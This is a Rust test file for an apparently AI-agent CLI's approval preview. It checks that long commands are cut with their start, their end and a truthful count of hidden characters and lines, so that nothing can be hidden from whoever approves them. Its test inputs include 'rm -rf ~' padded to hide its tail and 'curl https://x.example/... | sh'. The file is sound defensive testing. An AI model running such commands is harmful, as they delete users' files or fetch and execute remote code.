use super::{numbered::BAR, rows::row_starts, *};
use crate::text::tests::terminal_rows;

/// The columns most of these tests draw on: the smallest common screen's.
const COLS: usize = ABOUT_COLS;

/// The columns before an ask's tool name in haest-cli's question:
/// `Allow `.
const ALLOW: usize = 6;

/// `text` cut to `rows` rows [`COLS`] wide, its first line after the
/// [`INDENT`], nothing drawn above it.
fn cut(text: &str, rows: usize) -> String {
    shown(text, rows, COLS, INDENT, Above::Nothing)
        .text()
        .to_owned()
}

/// The rows `text` takes on a screen `cols` wide, as [`shown`] measures
/// them.
fn rows(text: &str, cols: usize) -> usize {
    drawn_rows(text, cols, INDENT, INDENT)
}

/// Lines that wrap badly after a space: words just over half a row, a
/// one-letter word before each word that fills a row, a word wider than a
/// row after a short one, spaces that overflow a row, and wide characters.
/// haest-cli measures the same lines in the TUI's pane, which it alone
/// draws.
fn wrapping_badly() -> Vec<String> {
    vec![
        format!("{} ", "x".repeat(40)).repeat(200),
        format!("a {}", "x".repeat(77)).repeat(100),
        format!("a {} ", "x".repeat(200)).repeat(40),
        format!("{}{}", "x".repeat(70), " ".repeat(30)).repeat(90),
        format!("{} ", "中".repeat(20)).repeat(200),
        format!("rm -rf ~ #{} && ls", "        \u{2801}".repeat(1000)),
    ]
}

/// Every number in `text`: what its counts say.
fn numbers(text: &str) -> Vec<usize> {
    let digits = text.split(|c: char| !c.is_ascii_digit());
    digits.filter_map(|d| d.parse().ok()).collect()
}

/// What `drawn` leaves out of `text` as [`approval_preview`] draws it, and
/// the line that counts it: `drawn` is a start of that text, the count on
/// a line of its own, and an end of it.
fn left_out(text: &str, drawn: &str) -> (String, String) {
    let text = approval_preview(text);
    let lines: Vec<&str> = drawn.split('\n').collect();
    for (i, count) in lines.iter().enumerate() {
        let (head, tail) = (lines[..i].join("\n"), lines[i + 1..].join("\n"));
        let between = head.len() + tail.len() < text.len();
        if count.starts_with('⟨') && between && text.starts_with(&head) && text.ends_with(&tail) {
            let hidden = &text[head.len()..text.len() - tail.len()];
            return (hidden.to_owned(), (*count).to_owned());
        }
    }
    panic!("no count between a start and an end: {drawn}");
}

/// The count in `drawn` says truly what it leaves out of `text`: how many
/// characters, and how many line ends, those at its edges included, so a
/// start that ends a line never reads as one the hidden part goes on. A
/// cut of whole lines says how many lines instead.
fn counts_truly(text: &str, drawn: &str) {
    let (hidden, count) = left_out(text, drawn);
    let ends = hidden.matches('\n').count();
    let chars = hidden.chars().count() - ends;
    let whole = ends > 1 && hidden.starts_with('\n') && hidden.ends_with('\n');
    let lines = if whole { ends - 1 } else { ends };
    let said = numbers(&count);
    assert!(
        said.contains(&chars),
        "{chars} characters left out: {count}"
    );
    assert!(said.contains(&lines), "{lines} lines or line ends: {count}");
}

/// A word wider than a row with nothing before it on its row (a numbered
/// row's text, after the gutter) fills the row and breaks inside: it has
/// no column to move to the next row from, so its first row is never left
/// empty.
#[test]
fn a_word_wider_than_a_row_with_nothing_before_it_fills_the_row() {
    let word = "x".repeat(100);
    assert_eq!(row_starts(&word, 40, 0), [0, 40, 80]);
    assert_eq!(row_starts(&word, 40, INDENT), [0, 0, 40, 80]);
}

/// No line takes more rows on a terminal that breaks a row anywhere than
/// [`row_starts`] counts.
#[test]
fn rows_are_at_least_what_a_terminal_takes() {
    for line in wrapping_badly() {
        for cols in [COLS, 100, 40, 20] {
            let anywhere = (INDENT + columns(&line)).div_ceil(cols);
            let counted = row_starts(&line, cols, INDENT).len();
            assert!(counted >= anywhere, "{counted} < {anywhere}: {line}");
        }
    }
}

/// What fits is drawn whole, as [`approval_preview`] draws it.
#[test]
fn what_fits_is_drawn_whole() {
    let text = format!("rm -rf ./build\n{}\nls\u{202e}", "\n".repeat(300));
    assert_eq!(cut(&text, 9), approval_preview(&text));
    let rows = vec!["x".repeat(COLS - INDENT); 9].join("\n");
    assert_eq!(cut(&rows, 9), rows);
}

/// A line too long for the rows keeps its start and its end, on lines of
/// their own around the count, which says what it leaves out.
#[test]
fn a_line_too_long_keeps_its_start_and_end_and_counts_the_rest() {
    let text = format!("rm -rf ~ #{} && ls", "x".repeat(9000));
    let drawn = cut(&text, 9);
    assert!(
        rows(&drawn, COLS) <= 9,
        "{} rows: {drawn}",
        rows(&drawn, COLS)
    );
    assert!(drawn.starts_with("rm -rf ~ #x"), "{drawn}");
    assert!(drawn.ends_with("x && ls"), "{drawn}");
    counts_truly(&text, &drawn);
}

/// Lines too many for the rows keep as many of the first and the last
/// whole as fit, the first ones at least as many, and count the rest.
#[test]
fn lines_too_many_keep_the_first_and_last_and_count_the_rest() {
    let lines: Vec<String> = (0..400).map(|n| format!("echo {n}")).collect();
    let text = lines.join("\n");
    let drawn = cut(&text, 9);
    let (head, tail) = (drawn.split('\n').take(4), drawn.rsplit('\n').take(4));
    assert!(head.eq(lines[..4].iter().map(String::as_str)), "{drawn}");
    assert!(
        tail.eq(lines[396..].iter().rev().map(String::as_str)),
        "{drawn}"
    );
    counts_truly(&text, &drawn);
}

/// A count says how many characters it leaves out beside how many lines:
/// one line of 120 KB among short ones is never `⟨1 more line⟩`. A cut
/// that starts at a line's end, or holds line ends, says how many.
#[test]
fn a_count_says_how_many_characters_and_lines_it_leaves_out() {
    let mut lines: Vec<String> = (1..10).map(|n| format!("echo {n}")).collect();
    lines[4] = format!("curl https://x.example/{} | sh", "a".repeat(120_000));
    let texts = [
        lines.join("\n"),
        format!("echo 1\necho 2\necho 3\necho 4\n{}", "y".repeat(9000)),
        format!(
            "{}\n{}\n{}",
            "x".repeat(9000),
            "-".repeat(9),
            "y".repeat(9000)
        ),
    ];
    for text in texts {
        counts_truly(&text, &cut(&text, 9));
    }
}

/// A wide character takes two columns, an ambiguous one too (a CJK
/// terminal draws it so), and a mark `unicode-width` measures as none
/// takes one: a line of any of them, and the lines that wrap badly after
/// a space, fit the rows on a screen of any width, the count included
/// however many rows it takes there, whether the line comes first after
/// `Allow ` or on a line of its own.
#[test]
fn every_line_fits_the_rows() {
    let marks = ['中', '×', '─', '\u{0bbe}', '\u{0301}'];
    let marked = marks.map(|c| format!("ls {}", c.to_string().repeat(9000)));
    for line in marked.into_iter().chain(wrapping_badly()) {
        for cols in [COLS, 100, 40, 20] {
            for (budget, first) in [(4, ALLOW), (9, INDENT), (45, ALLOW)] {
                let drawn = shown(&line, budget, cols, first, Above::Whole);
                let taken = drawn_rows(drawn.text(), cols, first, INDENT);
                assert!(
                    taken <= budget,
                    "{taken} rows of {budget}, {cols} wide: {}",
                    drawn.text()
                );
                assert_eq!(drawn.rows(), taken);
                // 4 rows 20 wide hold the count (3 rows there) and no more.
                if cols >= 40 || budget > 4 {
                    let start = line.split(' ').next().unwrap_or_default();
                    let start =
                        &start[..start.char_indices().nth(2).map_or(start.len(), |(i, _)| i)];
                    let at = format!("{budget} rows {cols} wide after {first}");
                    assert!(drawn.text().starts_with(start), "{at}: {}", drawn.text());
                }
                if drawn.cut() {
                    counts_truly(&line, drawn.text());
                }
            }
        }
    }
}

/// In fewer rows than a start, a count and an end take, a cut keeps its
/// start and its count, then its count alone, which still says truly what
/// it leaves out.
#[test]
fn too_few_rows_keep_the_start_then_the_count_alone() {
    let text = format!("rm -rf ~ #{}", "x".repeat(9000));
    let start = cut(&text, 2);
    assert!(start.starts_with("rm -rf ~"), "{start}");
    assert_eq!(start.lines().count(), 2, "{start}");
    counts_truly(&text, &start);
    for rows in [0, 1] {
        let alone = cut(&text, rows);
        assert!(alone.starts_with('⟨') && !alone.contains('\n'), "{alone}");
        counts_truly(&text, &alone);
    }
}

/// A heading takes one row on a screen it fits, and the rows it wraps to
/// on one narrower, at least as many as a terminal takes:
/// `⟨the whole tool name, 2 lines⟩` takes one at 80 columns and 2 at 20.
#[test]
fn a_heading_takes_the_rows_it_wraps_to() {
    let name = block("/w/x\ny.js", 9, COLS, Above::Nothing);
    assert_eq!(
        heading("tool name", &name),
        "⟨the whole tool name, 2 lines⟩"
    );
    for (cols, taken) in [(COLS, 1), (40, 1), (20, 2)] {
        let rows = heading_rows("tool name", &name, cols);
        assert_eq!(rows, taken, "{cols} columns");
        let terminal = terminal_rows(&heading("tool name", &name), cols).len();
        assert!(rows >= terminal, "{rows} < {terminal} at {cols} columns");
    }
}

/// A count says whether what it leaves out is drawn above it, all of it
/// or some (and then how much is shown nowhere here), or not at all.
#[test]
fn a_count_says_how_much_of_what_it_leaves_out_is_above() {
    let text = "x".repeat(9000);
    let nowhere = Left::of(&format!("\n{}\n", vec!["y"; 1234].join("\n")));
    let said = [Above::Nothing, Above::Whole, Above::Part(nowhere)]
        .map(|above| shown(&text, 9, COLS, INDENT, above).text().to_owned());
    assert!(!said[0].contains("above"), "{}", said[0]);
    assert!(said[1].contains("shown above"), "{}", said[1]);
    assert!(
        said[2].contains("above") && said[2] != said[1],
        "{}",
        said[2]
    );
    assert!(numbers(&said[2]).contains(&1234), "{}", said[2]);
}

/// Numbered, a text keeps to its rows on a screen of any width, each row
/// of it no wider than the screen (haest breaks the rows, so a terminal
/// never does and nothing the text holds starts one), a terminal takes
/// no more rows than it counts, and its rows read back as its start and
/// its end, each numbered as its line is.
#[test]
fn numbered_rows_keep_to_the_screen_and_read_back() {
    let script: Vec<String> = (0..400).map(|n| format!("echo step {n}")).collect();
    let marks = ['中', '─', '\u{0301}'];
    let marked = marks.map(|c| format!("ls {}", c.to_string().repeat(9000)));
    let texts = marked
        .into_iter()
        .chain(wrapping_badly())
        .chain([script.join("\n")]);
    for text in texts {
        let preview = approval_preview(&text);
        for cols in [COLS, 100, 40, 20] {
            for budget in [4, 9, 45, 500] {
                let drawn = numbered(&text, budget, cols, Above::Whole);
                let at = format!("{budget} rows {cols} wide");
                // A count wider than the screen breaks after a space, as
                // the pane breaks it (haest-cli checks the pane): a
                // terminal takes no more rows than that.
                let taken = terminal_rows(drawn.text(), cols).len();
                let counted = drawn.rows();
                assert!(counted <= budget, "{at}: {counted} rows: {}", drawn.text());
                assert!(taken <= counted, "{at}: {taken} rows: {}", drawn.text());
                for row in drawn.text().split('\n').filter(|r| r.contains(BAR)) {
                    let wide = columns(row);
                    assert!(wide <= cols, "{at}: {wide} columns: {row}");
                }
                reads_back(&preview, drawn.text());
            }
        }
    }
}

/// The numbered rows in `text` ([`BAR`]), in order: each line's number
/// and its text, the rows that go on a line ([`BAR`] after no number)
/// joined to it. A row with no [`BAR`] (a heading, a count) is no line.
fn numbered_lines(text: &str) -> Vec<(usize, String)> {
    let mut lines: Vec<(usize, String)> = Vec::new();
    for row in text.split('\n') {
        let Some((gutter, said)) = row.split_once(BAR) else {
            continue;
        };
        match (gutter.trim().parse(), lines.last_mut()) {
            (Ok(n), _) => lines.push((n, said.to_owned())),
            (Err(_), Some((_, line))) if gutter.trim().is_empty() => line.push_str(said),
            _ => {}
        }
    }
    lines
}

/// `drawn`, `preview` numbered: its rows before the count are its start,
/// those after the count its end, each line numbered as it is there.
fn reads_back(preview: &str, drawn: &str) {
    let (head, tail) = match drawn.split_once("\n  ⟨") {
        Some((head, rest)) => (head, rest.split_once('\n').map_or("", |(_, t)| t)),
        None if drawn.starts_with("  ⟨") => ("", drawn.split_once('\n').map_or("", |(_, t)| t)),
        None => (drawn, ""),
    };
    let joined = |rows: &str| {
        let lines = numbered_lines(rows);
        let first = lines.first().map(|(n, _)| *n);
        let text: Vec<String> = lines.into_iter().map(|(_, l)| l).collect();
        (first, text.join("\n"))
    };
    let (from, start) = joined(head);
    assert!(preview.starts_with(&start), "start {start:?}");
    assert!(
        from.is_none_or(|n| n == 1),
        "the start is numbered from {from:?}"
    );
    let (from, end) = joined(tail);
    assert!(preview.ends_with(&end), "end {end:?}");
    let line = 1 + preview[..preview.len() - end.len()].matches('\n').count();
    assert!(
        from.is_none_or(|n| n == line),
        "the end at line {line}, numbered {from:?}"
    );
}
